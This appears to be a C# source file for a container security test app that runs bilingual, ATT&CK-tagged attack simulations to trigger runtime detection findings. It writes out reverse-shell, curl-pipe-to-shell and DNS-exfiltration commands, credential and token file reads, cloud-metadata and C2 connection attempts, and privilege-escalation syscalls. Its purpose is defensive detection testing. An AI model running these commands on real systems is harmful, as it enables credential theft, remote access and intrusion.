using System.Diagnostics;
using System.Security.Cryptography;
using KomutaTestApp.Shop;

namespace KomutaTestApp.Security;

/// <summary>One line of text in both console languages.</summary>
public sealed record Text(string Tr, string En);

/// <summary>
/// A security scenario: a short attack story made of real attempts inside this
/// container. <see cref="Needs"/> lists what the attempt needs to get past the
/// kernel (root, a tool in the image, a mounted token, a honey path); a scenario
/// still runs without them and reports what the kernel refused.
/// </summary>
public sealed record SecurityScenario(
    string Id,
    string Group,
    Text Title,
    Text Story,
    Text Expect,
    string Severity,
    string Technique,
    string[] Needs,
    Func<ScenarioContext, CancellationToken, Task<List<ProbeStep>>> Run);

public sealed class ScenarioContext(SelfAddress self)
{
    public int Port => self.BaseUri.Port;
    public string PayloadUrl => $"http://127.0.0.1:{Port}/demo/security/payload.sh";
}

public static class SecurityCatalog
{
    public const string SaToken = "/var/run/secrets/kubernetes.io/serviceaccount/token";
    public const string HoneyRoot = "/opt/komuta/canary";

    public static IReadOnlyList<string> Groups { get; } = ["process", "file", "privilege", "network", "honey", "chain"];

    public static IReadOnlyList<SecurityScenario> All { get; } = Build();

    public static SecurityScenario? Find(string id) =>
        All.FirstOrDefault(s => string.Equals(s.Id, id, StringComparison.OrdinalIgnoreCase));

    private static List<SecurityScenario> Build() =>
    [
        // ── process execution ────────────────────────────────────────────────
        new("interactive-shell", "process",
            new("Etkileşimli shell", "Interactive shell"),
            new("Saldırgan uygulama container'ında komut vermeden bir shell açar ve komutları girdiden besler.",
                "An attacker opens a shell in the app container with no command and feeds it commands on stdin."),
            new("Bulgular: shell başlatıldı (Yüksek), süreç başlatıldı: sh / bash.",
                "Findings: shell started (High), process started: sh / bash."),
            "high", "T1059.004", ["tool:/bin/sh", "tool:/bin/bash"],
            async (_, ct) =>
            [
                await Probe.ExecAsync("/bin/sh", ["-s"], "id\nuname -sr\n", ct: ct),
                await Probe.ExecAsync("/bin/bash", ["--noprofile", "--norc", "-i"], "id\nexit\n", ct: ct),
            ]),
        new("shell-command", "process",
            new("Shell ile komut", "Command through a shell"),
            new("Uygulamanın kendisi sh -c ile sistem komutu çalıştırır (komut enjeksiyonunun tipik izi).",
                "The app runs a system command through sh -c (the typical trace of command injection)."),
            new("Bulgu: süreç başlatıldı: sh (Düşük).", "Finding: process started: sh (Low)."),
            "low", "T1059.004", ["tool:/bin/sh"],
            async (_, ct) => [await Probe.ExecAsync("/bin/sh", ["-c", "id; uname -sr; cat /etc/os-release | head -1"], ct: ct)]),
        new("reverse-shell", "process",
            new("Reverse shell", "Reverse shell"),
            new("bash /dev/tcp ve socat EXEC ile dışarıya shell bağlamaya çalışır. Hedef 127.0.0.1:9, bağlantı kurulmaz.",
                "Tries to connect a shell out with bash /dev/tcp and socat EXEC. The target is 127.0.0.1:9, so nothing connects."),
            new("Bulgu: reverse shell (Kritik).", "Finding: reverse shell (Critical)."),
            "critical", "T1059", ["tool:/bin/bash", "tool:/usr/bin/socat"],
            async (_, ct) =>
            [
                await Probe.ExecAsync("/bin/bash", ["-c", "/bin/bash -i >& /dev/tcp/127.0.0.1/9 0>&1"], timeoutMs: 5000, ct: ct),
                await Probe.ExecAsync("/usr/bin/socat", ["TCP:127.0.0.1:9,connect-timeout=2", "EXEC:/bin/true"], timeoutMs: 5000, ct: ct),
            ]),
        new("netcat", "process",
            new("Netcat", "Netcat"),
            new("nc ile yerel bir porta bağlantı dener (saldırganların İsviçre çakısı).",
                "Uses nc to try a local port (the attacker's Swiss army knife)."),
            new("Bulgu: süreç başlatıldı: nc (Kritik).", "Finding: process started: nc (Critical)."),
            "critical", "T1095", ["tool:/bin/nc"],
            async (_, ct) => [await Probe.ExecAsync("/bin/nc", ["-z", "-v", "-w", "2", "127.0.0.1", "9"], timeoutMs: 5000, ct: ct)]),
        new("port-scan", "process",
            new("Port taraması", "Port scan"),
            new("nmap ile pod'un kendi portlarını tarar (keşif). Yalnız 127.0.0.1 taranır.",
                "Scans the pod's own ports with nmap (discovery). Only 127.0.0.1 is scanned."),
            new("Bulgu: süreç başlatıldı: nmap (Kritik).", "Finding: process started: nmap (Critical)."),
            "critical", "T1046", ["tool:/usr/bin/nmap"],
            async (_, ct) =>
            [
                await Probe.ExecAsync("/usr/bin/nmap", ["-sT", "-Pn", "-n", "-p", "22,80,443,8080", "--max-retries", "0", "--host-timeout", "10s", "127.0.0.1"],
                    timeoutMs: 15000, ct: ct),
            ]),
        new("curl-pipe-shell", "process",
            new("curl | sh", "curl | sh"),
            new("Uzak bir betiği indirip doğrudan shell'e verir. Betik bu uygulamadan gelir ve zararsızdır.",
                "Downloads a script and pipes it straight into a shell. The script comes from this app and is harmless."),
            new("Bulgular: curl | sh deseni (Yüksek), süreç başlatıldı: curl, sh.",
                "Findings: curl | sh pattern (High), process started: curl, sh."),
            "high", "T1105", ["tool:/bin/sh", "tool:/usr/bin/curl"],
            async (ctx, ct) => [await Probe.ExecAsync("/bin/sh", ["-c", $"/usr/bin/curl -fsS {ctx.PayloadUrl} | /bin/sh"], ct: ct)]),
        new("download-tools", "process",
            new("İndirme araçları", "Download tools"),
            new("wget ve curl ile internetten dosya çeker (araç indirme).",
                "Fetches a file from the internet with wget and curl (tool transfer)."),
            new("Bulgular: süreç başlatıldı: wget, curl; dışarıya bağlantı.",
                "Findings: process started: wget, curl; outbound connection."),
            "medium", "T1105", ["tool:/usr/bin/wget", "tool:/usr/bin/curl"],
            async (_, ct) =>
            [
                await Probe.ExecAsync("/usr/bin/wget", ["-q", "-T", "3", "-t", "1", "-O", "/dev/null", "http://example.com/"], ct: ct),
                await Probe.ExecAsync("/usr/bin/curl", ["-sS", "-m", "3", "-o", "/dev/null", "http://example.com/"], ct: ct),
            ]),
        new("package-manager", "process",
            new("Paket yöneticisi", "Package manager"),
            new("Çalışan container'da apt-get ve dpkg çağırır (çalışma anında araç kurma girişimi).",
                "Calls apt-get and dpkg in the running container (an attempt to install tools at runtime)."),
            new("Bulgular: süreç başlatıldı: apt-get, dpkg.", "Findings: process started: apt-get, dpkg."),
            "medium", "T1072", ["tool:/usr/bin/apt-get", "tool:/usr/bin/dpkg"],
            async (_, ct) =>
            [
                await Probe.ExecAsync("/usr/bin/apt-get", ["-s", "install", "nmap"], ct: ct),
                await Probe.ExecAsync("/usr/bin/dpkg", ["-l", "openssl"], ct: ct),
            ]),
        new("remote-access", "process",
            new("Uzak erişim araçları", "Remote access tools"),
            new("ssh ve scp çalıştırır (yanal hareket hazırlığı).", "Runs ssh and scp (getting ready for lateral movement)."),
            new("Bulgular: süreç başlatıldı: ssh, scp.", "Findings: process started: ssh, scp."),
            "medium", "T1021.004", ["tool:/usr/bin/ssh", "tool:/usr/bin/scp"],
            async (_, ct) =>
            [
                await Probe.ExecAsync("/usr/bin/ssh", ["-V"], ct: ct),
                await Probe.ExecAsync("/usr/bin/scp", [], ct: ct),
            ]),
        new("dropped-binary", "process",
            new("Bırakılan çalıştırılabilir", "Dropped executable"),
            new("/tmp'ye bir çalıştırılabilir kopyalar, chmod +x yapar, çalıştırır ve siler.",
                "Copies an executable to /tmp, makes it executable, runs it and deletes it."),
            new("Bulgu: /tmp'den süreç başlatıldı.", "Finding: process started from /tmp."),
            "high", "T1105", ["tool:/bin/chmod"],
            async (_, ct) => await DroppedBinaryAsync(ct)),

        // ── sensitive files ──────────────────────────────────────────────────
        new("passwd-read", "file",
            new("/etc/passwd okuma", "Read /etc/passwd"),
            new("Kullanıcı listesini okur (keşif).", "Reads the user list (discovery)."),
            new("Bulgu: /etc/passwd dosyasına erişim (Yüksek).", "Finding: file access to /etc/passwd (High)."),
            "high", "T1087.001", [],
            async (_, ct) => [await Probe.ReadAsync("/etc/passwd", ct)]),
        new("shadow-read", "file",
            new("/etc/shadow okuma", "Read /etc/shadow"),
            new("Parola özetlerini okumaya çalışır.", "Tries to read the password hashes."),
            new("Bulgu: /etc/shadow dosyasına erişim (Yüksek). Root olmadan çekirdek reddeder.",
                "Finding: file access to /etc/shadow (High). Without root the kernel refuses it."),
            "high", "T1003.008", ["root"],
            async (_, ct) => [await Probe.ReadAsync("/etc/shadow", ct)]),
        new("environ-read", "file",
            new("Süreç ortamını okuma", "Read process environment"),
            new("/proc/*/environ ile çalışan süreçlerin ortam değişkenlerini (gizli anahtarlar dahil) okur. İçerik gösterilmez.",
                "Reads the environment of running processes (secrets included) through /proc/*/environ. The content is not shown."),
            new("Bulgu: /proc/1/environ dosyasına erişim (Yüksek).", "Finding: file access to /proc/1/environ (High)."),
            "high", "T1552.007", [],
            async (_, ct) =>
            [
                await Probe.ReadAsync("/proc/1/environ", ct),
                await Probe.ReadAsync("/proc/self/environ", ct),
            ]),
        new("sa-token", "file",
            new("Servis hesabı token'ı", "Service account token"),
            new("Kubernetes servis hesabı token'ını okumaya çalışır. Token yalnız uzunluk olarak raporlanır.",
                "Tries to read the Kubernetes service account token. Only its length is reported."),
            new("Bulgu: token çalma (Kritik). Token pod'a bağlı değilse okunacak dosya yoktur.",
                "Finding: token theft (Critical). If no token is mounted there is no file to read."),
            "critical", "T1528", ["sa-token"],
            async (_, ct) => [await Probe.ReadAsync(SaToken, ct)]),
        new("ssh-keys", "file",
            new("SSH anahtarları", "SSH keys"),
            new("root'un SSH anahtarlarını ve bulut kimlik dosyalarını arar.",
                "Looks for root's SSH keys and cloud credential files."),
            new("Bulgu: /root altına erişim (Yüksek).", "Finding: file access under /root (High)."),
            "high", "T1552.004", ["root"],
            async (_, ct) =>
            [
                Probe.List("/root"),
                await Probe.ReadAsync("/root/.ssh/id_rsa", ct),
                await Probe.ReadAsync("/root/.aws/credentials", ct),
            ]),
        new("tls-keys", "file",
            new("TLS özel anahtarları", "TLS private keys"),
            new("/etc/ssl/private dizinini listeler.", "Lists /etc/ssl/private."),
            new("Bulgu: /etc/ssl/private erişimi (Yüksek).", "Finding: access to /etc/ssl/private (High)."),
            "high", "T1552.004", ["root"],
            (_, _) => Task.FromResult<List<ProbeStep>>([Probe.List("/etc/ssl/private")])),
        new("system-tamper", "file",
            new("Sistem dosyalarını değiştirme", "Tamper with system files"),
            new("/etc/passwd, cron ve ld.so.preload'u yazmak için açar. Hiçbir şey yazılmaz.",
                "Opens /etc/passwd, cron and ld.so.preload for writing. Nothing is written."),
            new("Bulgu: korunan dosyaya yazma girişimi. Root olmadan çekirdek reddeder.",
                "Finding: write attempt on a protected file. Without root the kernel refuses it."),
            "high", "T1543", ["root"],
            (_, _) => Task.FromResult<List<ProbeStep>>(
            [
                Probe.OpenForWrite("/etc/passwd"),
                Probe.OpenForWrite("/etc/cron.d/komuta-demo"),
                Probe.OpenForWrite("/etc/ld.so.preload"),
            ])),

        // ── privilege escalation ─────────────────────────────────────────────
        new("setuid-root", "privilege",
            new("root'a geçme", "Become root"),
            new("setuid(0) ve setgid(0) çağırır.", "Calls setuid(0) and setgid(0)."),
            new("Bulgu: yetki yükseltme (Yüksek).", "Finding: privilege escalation (High)."),
            "high", "T1548", [],
            (_, _) => Task.FromResult<List<ProbeStep>>(
            [
                Probe.Syscall("setuid(0)", () => Native.setuid(0)),
                Probe.Syscall("setgid(0)", () => Native.setgid(0)),
            ])),
        new("ptrace", "privilege",
            new("Süreç enjeksiyonu (ptrace)", "Process injection (ptrace)"),
            new("Bir alt sürece ptrace ile bağlanır ve hemen ayrılır.", "Attaches to a child process with ptrace and detaches at once."),
            new("Bulgu: ptrace (Yüksek).", "Finding: ptrace (High)."),
            "high", "T1055.008", ["tool:/bin/sleep"],
            async (_, ct) => await PtraceAsync(ct)),
        new("raw-socket", "privilege",
            new("Ham soket", "Raw socket"),
            new("Ham ICMP soketi açar (paket sahteciliği için CAP_NET_RAW).", "Opens a raw ICMP socket (CAP_NET_RAW, for packet spoofing)."),
            new("Bulgu: CAP_NET_RAW kullanımı.", "Finding: CAP_NET_RAW use."),
            "medium", "T1095", [],
            (_, _) => Task.FromResult<List<ProbeStep>>([Probe.RawSocket()])),
        new("mount", "privilege",
            new("Dosya sistemi bağlama", "Mount a file system"),
            new("tmpfs bağlamayı ve /proc'u yeniden bağlamayı dener (container kaçışı).",
                "Tries to mount a tmpfs and remount /proc (container escape)."),
            new("Bulgu: mount (Yüksek).", "Finding: mount (High)."),
            "high", "T1611", ["tool:/bin/mount"],
            async (_, ct) =>
            {
                var mount = await Probe.ExecAsync("/bin/mount", ["-t", "tmpfs", "komuta-demo", "/mnt"], ct: ct);
                return mount.Verdict == Verdict.Allowed && mount.Detail.StartsWith("exit 0", StringComparison.Ordinal)
                    ? [mount, await Probe.ExecAsync("/bin/umount", ["/mnt"], ct: ct)]
                    : [mount];
            }),
        new("namespace-escape", "privilege",
            new("Namespace değiştirme", "Namespace change"),
            new("unshare ile yeni mount/UTS namespace'i açmaya çalışır.", "Tries to open new mount/UTS namespaces with unshare."),
            new("Bulgu: namespace değişikliği (Yüksek).", "Finding: namespace change (High)."),
            "high", "T1611", ["tool:/usr/bin/unshare"],
            async (_, ct) => [await Probe.ExecAsync("/usr/bin/unshare", ["--mount", "--uts", "/bin/true"], ct: ct)]),
        new("kernel-module", "privilege",
            new("Çekirdek modülü yükleme", "Load a kernel module"),
            new("Geçersiz bir dosyadan çekirdek modülü yüklemeyi dener.", "Tries to load a kernel module from an invalid file."),
            new("Bulgu: modül yükleme (Yüksek).", "Finding: module load (High)."),
            "high", "T1547.006", [],
            (_, _) => Task.FromResult<List<ProbeStep>>([KernelModule()])),
        new("capability-abuse", "privilege",
            new("Yetenek kötüye kullanımı", "Capability abuse"),
            new("sethostname, chown ve mknod çağırır; başarılı olursa geri alır.",
                "Calls sethostname, chown and mknod, and undoes them if they succeed."),
            new("Bulgu: yetki gerektiren çağrılar. Yetenekler kaldırıldığı için reddedilir.",
                "Finding: privileged calls. They are refused because capabilities are dropped."),
            "medium", "T1548", [],
            (_, _) => Task.FromResult(CapabilityAbuse())),

        // ── network ──────────────────────────────────────────────────────────
        new("cloud-metadata", "network",
            new("Bulut metadata servisi", "Cloud metadata service"),
            new("169.254.169.254'e 6 kez bağlanmaya çalışır (bulut kimlik bilgisi çalma).",
                "Tries 169.254.169.254 six times (stealing cloud credentials)."),
            new("Bulgu: engellenen çıkış bağlantısı (Yüksek), en az 5 düşen bağlantı.",
                "Finding: blocked egress (High), at least 5 dropped connections."),
            "high", "T1552.005", [],
            async (_, ct) => await RepeatAsync("169.254.169.254", 80, 6, ct)),
        new("c2-beacon", "network",
            new("Komuta-kontrol sinyali", "Command-and-control beacon"),
            new("Bilinen C2 portlarına (4444, 6667) dışarı bağlanmaya çalışır. Hedefler belgelendirme adresleridir.",
                "Tries outbound connections to known C2 ports (4444, 6667). The targets are documentation addresses."),
            new("Bulgular: dışarıya bağlantı; düşürülürse engellenen çıkış.",
                "Findings: outbound connection; blocked egress if dropped."),
            "medium", "T1571", [],
            async (_, ct) =>
            [
                .. await RepeatAsync("203.0.113.77", 4444, 3, ct),
                .. await RepeatAsync("198.51.100.23", 6667, 3, ct),
            ]),
        new("dns-exfil", "network",
            new("DNS ile veri sızdırma", "DNS exfiltration"),
            new("Veriyi uzun DNS etiketlerine gömerek sorgular.", "Sends data hidden in long DNS labels."),
            new("Bulgu: şüpheli DNS (Yüksek), 40+ karakterlik etiket.", "Finding: suspicious DNS (High), a 40+ character label."),
            "high", "T1048.003", [],
            async (_, ct) =>
            [
                await Probe.ResolveAsync($"exfil-{RandomNumberGenerator.GetHexString(8, true)}.attacker-c2.example", ct),
                await Probe.ResolveAsync($"{Convert.ToHexString(RandomNumberGenerator.GetBytes(24)).ToLowerInvariant()}.data-exfil.attacker-c2.example", ct),
            ]),

        // ── honey path ───────────────────────────────────────────────────────
        new("honey-path", "honey",
            new("Tuzak dosya (honey path)", "Honey path"),
            new("Security Center'da tanımlı tuzak dosyaları bulup okur. Gerçek bir saldırgan bunları gizli anahtar sanır.",
                "Finds and reads the decoy files defined in Security Center. A real attacker takes them for secrets."),
            new("Bulgu: tuzak dosya tetiklendi (Kritik).", "Finding: honey path tripped (Critical)."),
            "critical", "T1552.001", ["honey-path"],
            async (_, ct) => await HoneyPathAsync(ct)),

        // ── chains ───────────────────────────────────────────────────────────
        new("attack-chain", "chain",
            new("Saldırı zinciri", "Attack chain"),
            new("Shell → curl | sh → keşif → ortam değişkenleri → C2 → reverse shell. Adımlar arasında 0,8 sn.",
                "Shell → curl | sh → discovery → environment → C2 → reverse shell. 0.8 s between steps."),
            new("Aynı servis için ardışık bulgular; zaman çizelgesinde tek bir hikâye.",
                "Consecutive findings for the same service; one story on the timeline."),
            "critical", "TA0002", ["tool:/bin/sh", "tool:/usr/bin/curl", "tool:/bin/bash"],
            async (ctx, ct) => await ChainAsync(ct,
                () => Probe.ExecAsync("/bin/sh", ["-s"], "id\n", ct: ct),
                () => Probe.ExecAsync("/bin/sh", ["-c", $"/usr/bin/curl -fsS {ctx.PayloadUrl} | /bin/sh"], ct: ct),
                () => Probe.ReadAsync("/etc/passwd", ct),
                () => Probe.ReadAsync("/proc/1/environ", ct),
                () => Probe.ConnectAsync("203.0.113.77", 4444, 2000, ct),
                () => Probe.ExecAsync("/bin/bash", ["-c", "/bin/bash -i >& /dev/tcp/127.0.0.1/9 0>&1"], timeoutMs: 5000, ct: ct))),
        new("credential-theft", "chain",
            new("Kimlik bilgisi hırsızlığı", "Credential theft"),
            new("Ortam değişkenleri → servis hesabı token'ı → bulut metadata servisi.",
                "Process environment → service account token → cloud metadata service."),
            new("Kimlik bilgisine yönelik ardışık bulgular.", "Consecutive credential access findings."),
            "critical", "TA0006", [],
            async (_, ct) => await ChainAsync(ct,
                () => Probe.ReadAsync("/proc/1/environ", ct),
                () => Probe.ReadAsync(SaToken, ct),
                () => Probe.ConnectAsync("169.254.169.254", 80, 2000, ct),
                () => Probe.ConnectAsync("169.254.169.254", 80, 2000, ct),
                () => Probe.ConnectAsync("169.254.169.254", 80, 2000, ct),
                () => Probe.ConnectAsync("169.254.169.254", 80, 2000, ct),
                () => Probe.ConnectAsync("169.254.169.254", 80, 2000, ct))),
        new("privesc-chain", "chain",
            new("Yetki yükseltme zinciri", "Privilege escalation chain"),
            new("setuid(0) → unshare → ptrace → çekirdek modülü.", "setuid(0) → unshare → ptrace → kernel module."),
            new("Yetki yükseltmeye yönelik ardışık bulgular.", "Consecutive privilege escalation findings."),
            "high", "TA0004", ["tool:/usr/bin/unshare"],
            async (_, ct) => await ChainAsync(ct,
                () => Task.FromResult(Probe.Syscall("setuid(0)", () => Native.setuid(0))),
                () => Probe.ExecAsync("/usr/bin/unshare", ["--mount", "/bin/true"], ct: ct),
                async () => (await PtraceAsync(ct)).Last(),
                () => Task.FromResult(KernelModule()))),
    ];

    // ── composite probes ─────────────────────────────────────────────────────

    private static async Task<List<ProbeStep>> ChainAsync(CancellationToken ct, params Func<Task<ProbeStep>>[] steps)
    {
        var results = new List<ProbeStep>();
        foreach (var step in steps)
        {
            if (results.Count > 0) await Task.Delay(800, ct);
            results.Add(await step());
        }
        return results;
    }

    private static async Task<List<ProbeStep>> RepeatAsync(string host, int port, int times, CancellationToken ct)
    {
        var steps = new List<ProbeStep>();
        for (var i = 0; i < times; i++) steps.Add(await Probe.ConnectAsync(host, port, 2000, ct));
        return steps;
    }

    private static async Task<List<ProbeStep>> DroppedBinaryAsync(CancellationToken ct)
    {
        const string dropped = "/tmp/komuta-dropped";
        var steps = new List<ProbeStep>();
        var watch = Stopwatch.StartNew();
        try
        {
            File.Copy("/usr/bin/id", dropped, overwrite: true);
            steps.Add(new ProbeStep($"copy /usr/bin/id to {dropped}", Verdict.Allowed, "copied", watch.ElapsedMilliseconds));
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            steps.Add(new ProbeStep($"copy /usr/bin/id to {dropped}", Verdict.Denied, Probe.Trim(ex.Message), watch.ElapsedMilliseconds));
            return steps;
        }
        try
        {
            steps.Add(await Probe.ExecAsync("/bin/chmod", ["+x", dropped], ct: ct));
            steps.Add(await Probe.ExecAsync(dropped, [], ct: ct));
        }
        finally
        {
            File.Delete(dropped);
        }
        return steps;
    }

    private static async Task<List<ProbeStep>> PtraceAsync(CancellationToken ct)
    {
        var steps = new List<ProbeStep>();
        Process? child;
        try
        {
            child = Process.Start(new ProcessStartInfo("/bin/sleep", "5") { UseShellExecute = false });
        }
        catch (System.ComponentModel.Win32Exception ex)
        {
            steps.Add(new ProbeStep("start /bin/sleep 5", Verdict.Error, ex.Message, 0));
            return steps;
        }
        if (child is null) return steps;
        using (child)
        {
            await Task.Delay(100, ct);
            var pid = child.Id;
            steps.Add(Probe.Syscall($"ptrace(PTRACE_ATTACH, {pid})",
                () => (int)Native.ptrace(Native.PTRACE_ATTACH, pid, IntPtr.Zero, IntPtr.Zero),
                () =>
                {
                    Thread.Sleep(50);
                    Native.ptrace(Native.PTRACE_DETACH, pid, IntPtr.Zero, IntPtr.Zero);
                }));
            try { child.Kill(); } catch (InvalidOperationException) { }
        }
        return steps;
    }

    private static ProbeStep KernelModule()
    {
        const string path = "/tmp/komuta-demo.ko";
        try
        {
            File.WriteAllBytes(path, "not a kernel module"u8.ToArray());
            using var handle = File.OpenHandle(path);
            var fd = (int)handle.DangerousGetHandle();
            return Probe.Syscall("finit_module(/tmp/komuta-demo.ko)", () => Native.FinitModule(fd));
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            return new ProbeStep("finit_module(/tmp/komuta-demo.ko)", Verdict.Error, Probe.Trim(ex.Message), 0);
        }
        finally
        {
            File.Delete(path);
        }
    }

    private static List<ProbeStep> CapabilityAbuse()
    {
        var hostname = Environment.MachineName;
        const string node = "/tmp/komuta-dev";
        const uint charDevice = 0x2000 | 0x180; // S_IFCHR | 0600
        const ulong devNull = (1 << 8) | 3;     // makedev(1, 3)
        return
        [
            Probe.Syscall("sethostname(komuta-probe) (CAP_SYS_ADMIN)",
                () => Native.sethostname(Native.Ascii("komuta-probe"), (nuint)"komuta-probe".Length),
                () => Native.sethostname(Native.Ascii(hostname), (nuint)hostname.Length)),
            Probe.Syscall("chown(/etc/hostname, 0, 0) (CAP_CHOWN)", () => Native.chown("/etc/hostname", 0, 0)),
            Probe.Syscall("mknod(/tmp/komuta-dev, char 1:3) (CAP_MKNOD)",
                () => Native.mknod(node, charDevice, devNull),
                () => Native.unlink(node)),
        ];
    }

    private static async Task<List<ProbeStep>> HoneyPathAsync(CancellationToken ct)
    {
        var files = SecurityEnvironment.HoneyFiles();
        if (files.Count == 0)
        {
            return
            [
                new ProbeStep($"look for decoy files under {HoneyRoot}", Verdict.Skipped,
                    "no honey path here: define one in Security Center, then redeploy the service", 0),
            ];
        }
        var steps = new List<ProbeStep>();
        foreach (var file in files.Take(5)) steps.Add(await Probe.ReadAsync(file, ct));
        return steps;
    }
}
